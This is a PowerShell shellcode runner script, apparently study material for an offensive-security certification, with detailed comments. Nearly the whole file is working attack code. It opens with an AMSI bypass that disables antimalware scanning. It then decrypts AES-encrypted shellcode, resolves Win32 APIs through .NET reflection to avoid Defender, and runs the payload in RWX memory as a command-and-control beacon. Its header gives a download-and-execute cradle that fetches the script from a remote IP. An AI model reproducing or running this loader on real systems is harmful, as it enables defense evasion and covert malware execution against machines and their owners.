<#
╔══════════════════════════════════════════════════════════════════════════════╗
║          POWERSHELL REFLECTION RUNNER - OSEP CORE TECHNIQUE                  ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  What this does:                                                             ║
║  - Calls Windows API functions WITHOUT using Add-Type (which writes C# to   ║
║    disk and compiles it — triggering Defender)                                ║
║  - Instead uses .NET reflection to find APIs already loaded in memory        ║
║  - This is the FOUNDATIONAL technique for OSEP PowerShell payloads          ║
║                                                                              ║
║  Two key functions:                                                          ║
║  1. LookupFunc   — finds a Win32 API address in a loaded DLL                ║
║  2. getDelegateType — creates a callable .NET delegate for that address     ║
║                                                                              ║
║  Encryption: AES-256-CBC (from aes_encoder.py)                               ║
║  AMSI:       Built-in bypass (runs automatically)                            ║
║  C2:         Adaptix shellcode                                               ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  USAGE:                                                                      ║
║    powershell -ep bypass -f ps_runner_reflection.ps1                         ║
║    IEX(New-Object Net.WebClient).DownloadString('http://IP/runner.ps1')      ║
║                                                                              ║
║  WORKFLOW:                                                                   ║
║    1. python3 aes_encoder.py agent.bin -p "P@ss" -o powershell               ║
║    2. Paste salt, IV, encrypted shellcode into this script                    ║
║    3. Run on target                                                          ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# AMSI BYPASS — Runs automatically before anything else
# ============================================================
# WHY: PowerShell sends every command through AMSI (Antimalware Scan Interface).
# If AMSI is active, Defender will catch our shellcode even in memory.
# This sets amsiInitFailed = true, making AMSI think it failed to start.

$a = [Ref].Assembly.GetTypes() | ForEach-Object {
    if ($_.Name -like '*iUtils') { $_ }
}
# $a is now the AmsiUtils type (we found it without spelling "AmsiUtils")

# Get all non-public static fields and find the one containing "Context"
$f = $a.GetFields('NonPublic,Static') | Where-Object { $_.Name -like '*Context' }

# Set amsiContext to zero — AMSI thinks it never initialized
$f.SetValue($null, [IntPtr]::Zero)

# ============================================================
# AES DECRYPTION PARAMETERS
# ============================================================
# Paste output from: python3 aes_encoder.py agent.bin -p "YourPassword" -o powershell
# The encoder gives you these four values:

$aesPassword = "OSEPPassword2024!"       # <-- CHANGE: Your encryption password
$aesIterations = 100000                   # <-- Must match encoder setting

# Salt — 16 random bytes from the encoder
[Byte[]] $aesSalt = @(
    0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
    0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
)

# IV — 16 random bytes from the encoder  
[Byte[]] $aesIV = @(
    0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
    0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
)

# Encrypted shellcode — the big array from the encoder
[Byte[]] $encryptedShellcode = @(
    0x00,0x01,0x02,0x03  # <-- REPLACE with actual encrypted shellcode
)

# ============================================================
# FUNCTION: AES-256-CBC DECRYPTION
# ============================================================
# WHY AES: XOR is single-byte, AV reverses it instantly.
# AES-256 with PBKDF2 key derivation is cryptographically secure.
# The shellcode looks like pure random data until we decrypt it.

function Invoke-AESDecrypt {
    param(
        [Byte[]]$CipherText,
        [String]$Password,
        [Byte[]]$Salt,
        [Byte[]]$IV,
        [Int]$Iterations
    )
    
    # PBKDF2 — derives a 256-bit key from our password + salt
    # Same algorithm as .NET Rfc2898DeriveBytes (used in our C# runners too)
    $kdf = New-Object System.Security.Cryptography.Rfc2898DeriveBytes(
        $Password, $Salt, $Iterations,
        [System.Security.Cryptography.HashAlgorithmName]::SHA256
    )
    $key = $kdf.GetBytes(32)  # 32 bytes = 256 bits
    
    # Create AES decryptor with our derived key and IV
    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.Key = $key
    $aes.IV = $IV
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    
    $decryptor = $aes.CreateDecryptor()
    $plaintext = $decryptor.TransformFinalBlock($CipherText, 0, $CipherText.Length)
    
    $aes.Dispose()
    $kdf.Dispose()
    
    return $plaintext
}

# ============================================================
# FUNCTION: LookupFunc — Find a Win32 API address in memory
# ============================================================
# HOW IT WORKS:
# 1. We need GetModuleHandle (gets a DLL's base address)
#    and GetProcAddress (gets a function's address within that DLL)
# 2. Both of these are already available inside System.dll as
#    Microsoft.Win32.UnsafeNativeMethods
# 3. We use .NET reflection to call them without importing anything

function LookupFunc {
    param(
        [String]$moduleName,   # e.g. "kernel32.dll"
        [String]$functionName  # e.g. "VirtualAlloc"
    )
    
    # Step 1: Find System.dll in currently loaded assemblies
    # It's always loaded because PowerShell is a .NET application
    $systemAssembly = ([AppDomain]::CurrentDomain.GetAssemblies() |
        Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1] -eq 'System.dll' })
    
    # Step 2: Get the UnsafeNativeMethods class (contains GetModuleHandle & GetProcAddress)
    $unsafeNativeMethods = $systemAssembly.GetType('Microsoft.Win32.UnsafeNativeMethods')
    
    # Step 3: Get GetModuleHandle method reference
    $getModuleHandle = $unsafeNativeMethods.GetMethod('GetModuleHandle')
    
    # Step 4: Call GetModuleHandle to get the DLL's base address
    # e.g., GetModuleHandle("kernel32.dll") → returns handle to kernel32
    $moduleHandle = $getModuleHandle.Invoke($null, @($moduleName))
    
    # Step 5: Get GetProcAddress method reference
    # Note: There are multiple overloads, we need the one that takes (HandleRef, String)
    $getProcAddress = $unsafeNativeMethods.GetMethod(
        'GetProcAddress',
        [Type[]]@([System.Runtime.InteropServices.HandleRef], [String])
    )
    
    # Step 6: Call GetProcAddress to get the function's actual memory address
    # We wrap moduleHandle in a HandleRef as required by this overload
    $handleRef = New-Object System.Runtime.InteropServices.HandleRef(
        (New-Object IntPtr), $moduleHandle
    )
    
    return $getProcAddress.Invoke($null, @($handleRef, $functionName))
    # Returns: IntPtr pointing to the function in memory
}

# ============================================================
# FUNCTION: getDelegateType — Create a callable delegate
# ============================================================
# WHY WE NEED THIS:
# LookupFunc gives us a raw memory address, but we can't just "call" an address.
# We need to create a .NET delegate type that describes the function's signature
# (what parameters it takes, what it returns), then bind the address to it.
#
# This is like creating a function pointer in C — we're telling .NET:
# "This memory address is a function that takes these args and returns this type"

function getDelegateType {
    param(
        [Type[]]$argTypes,                    # Parameter types (e.g., [IntPtr], [UInt32])
        [Type]$returnType = [Void]            # Return type (default: void)
    )
    
    # Step 1: Create a dynamic assembly in memory (never written to disk!)
    $assemblyName = New-Object System.Reflection.AssemblyName('ReflectedDelegate')
    $assemblyBuilder = [AppDomain]::CurrentDomain.DefineDynamicAssembly(
        $assemblyName,
        [System.Reflection.Emit.AssemblyBuilderAccess]::Run  # Run = in-memory only
    )
    
    # Step 2: Create a module inside the assembly
    $moduleBuilder = $assemblyBuilder.DefineDynamicModule('InMemModule', $false)
    
    # Step 3: Define our custom delegate type
    # A delegate in .NET is a type-safe function pointer
    $typeBuilder = $moduleBuilder.DefineType(
        'MyDelegateType',
        'Class, Public, Sealed, AnsiClass, AutoClass',
        [System.MulticastDelegate]  # All delegates inherit from MulticastDelegate
    )
    
    # Step 4: Define the constructor (required for delegate types)
    $ctorBuilder = $typeBuilder.DefineConstructor(
        'RTSpecialName, HideBySig, Public',
        [System.Reflection.CallingConventions]::Standard,
        $argTypes
    )
    $ctorBuilder.SetImplementationFlags('Runtime, Managed')
    
    # Step 5: Define the Invoke method with our parameter/return types
    $methodBuilder = $typeBuilder.DefineMethod(
        'Invoke',
        'Public, HideBySig, NewSlot, Virtual',
        $returnType,
        $argTypes
    )
    $methodBuilder.SetImplementationFlags('Runtime, Managed')
    
    # Step 6: Create and return the type
    return $typeBuilder.CreateType()
}

# ============================================================
# MAIN EXECUTION — Decrypt and Run Shellcode
# ============================================================

# --- Step 1: Decrypt the shellcode ---
$shellcode = Invoke-AESDecrypt -CipherText $encryptedShellcode `
    -Password $aesPassword -Salt $aesSalt -IV $aesIV -Iterations $aesIterations

# --- Step 2: Resolve Win32 API addresses using LookupFunc ---

# VirtualAlloc — allocates executable memory
#   IntPtr VirtualAlloc(IntPtr addr, uint size, uint allocType, uint protect)
$vaAddr = LookupFunc "kernel32.dll" "VirtualAlloc"
$vaDelegate = getDelegateType @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr])
$VirtualAlloc = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $vaAddr, $vaDelegate
)

# CreateThread — creates a new thread to execute our shellcode
#   IntPtr CreateThread(IntPtr attr, uint stackSz, IntPtr startAddr, IntPtr param, uint flags, IntPtr threadId)
$ctAddr = LookupFunc "kernel32.dll" "CreateThread"
$ctDelegate = getDelegateType @([IntPtr], [UInt32], [IntPtr], [IntPtr], [UInt32], [IntPtr]) ([IntPtr])
$CreateThread = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $ctAddr, $ctDelegate
)

# WaitForSingleObject — waits for thread to finish (keeps process alive)
#   UInt32 WaitForSingleObject(IntPtr handle, Int32 milliseconds)
$wfsoAddr = LookupFunc "kernel32.dll" "WaitForSingleObject"
$wfsoDelegate = getDelegateType @([IntPtr], [Int32]) ([Int32])
$WaitForSingleObject = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    $wfsoAddr, $wfsoDelegate
)

# --- Step 3: Allocate RWX memory ---
# MEM_COMMIT (0x1000) | MEM_RESERVE (0x2000) = 0x3000
# PAGE_EXECUTE_READWRITE (0x40) — memory can be read, written, and executed
$mem = $VirtualAlloc.Invoke(
    [IntPtr]::Zero,              # Let Windows choose the address
    [UInt32]$shellcode.Length,    # Size = shellcode length
    [UInt32]0x3000,              # MEM_COMMIT | MEM_RESERVE
    [UInt32]0x40                 # PAGE_EXECUTE_READWRITE
)

# --- Step 4: Copy decrypted shellcode into allocated memory ---
[System.Runtime.InteropServices.Marshal]::Copy(
    $shellcode, 0, $mem, $shellcode.Length
)

# --- Step 5: Create thread pointing to our shellcode ---
$hThread = $CreateThread.Invoke(
    [IntPtr]::Zero,    # Default security attributes
    [UInt32]0,         # Default stack size
    $mem,              # Start address = our shellcode
    [IntPtr]::Zero,    # No parameter
    [UInt32]0,         # Run immediately (not suspended)
    [IntPtr]::Zero     # Don't need thread ID
)

# --- Step 6: Wait forever for the shellcode thread ---
# -1 (0xFFFFFFFF) = INFINITE wait
# Without this, the PowerShell process would exit and kill our beacon
$WaitForSingleObject.Invoke($hThread, [Int32]0xFFFFFFFF) | Out-Null

<#
══════════════════════════════════════════════════════════════════
KEY CONCEPTS FOR EXAM:

WHY REFLECTION INSTEAD OF Add-Type?
  Add-Type compiles C# code → writes a .cs file to disk → csc.exe compiles it
  This triggers Defender because:
    1. File write to TEMP directory
    2. csc.exe compiler invocation (suspicious behavior)
    3. The compiled DLL contains P/Invoke signatures Defender recognizes
  
  Reflection avoids ALL of this — everything stays in memory.

WHY DO WE NEED getDelegateType?
  .NET can't just call a raw memory address. It needs to know:
    - How many parameters the function takes
    - What type each parameter is
    - What the function returns
  A delegate encodes all of this, like a C function pointer with type info.

WHAT'S THE EXECUTION FLOW?
  1. AMSI bypass → disables script scanning
  2. AES decrypt → recovers shellcode from encrypted blob
  3. LookupFunc → finds VirtualAlloc/CreateThread addresses via reflection
  4. getDelegateType → creates callable wrappers for those addresses
  5. VirtualAlloc → allocates RWX memory
  6. Marshal.Copy → copies shellcode into that memory
  7. CreateThread → starts executing shellcode in a new thread
  8. WaitForSingleObject → keeps PowerShell alive while beacon runs
══════════════════════════════════════════════════════════════════
#>
